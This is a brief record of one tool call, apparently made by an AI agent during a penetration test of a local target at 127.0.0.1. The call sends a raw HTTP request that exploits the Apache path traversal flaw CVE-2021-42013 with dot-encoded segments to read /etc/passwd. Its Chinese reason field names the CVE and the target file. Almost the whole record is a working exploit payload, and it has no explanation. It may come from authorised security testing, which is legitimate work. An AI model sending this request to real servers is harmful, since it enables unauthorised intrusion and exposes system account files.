# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"CVE-2021-42013 路径穿越读取 /etc/passwd","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"no","packet":"GET /.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1\r\nHost: 127.0.0.1:32935\r\nUser-Agent: curl/7.68.0\r\nAccept: */*\r\n\r\n","timeout":10},"identifier":"traversal_passwd"}
```

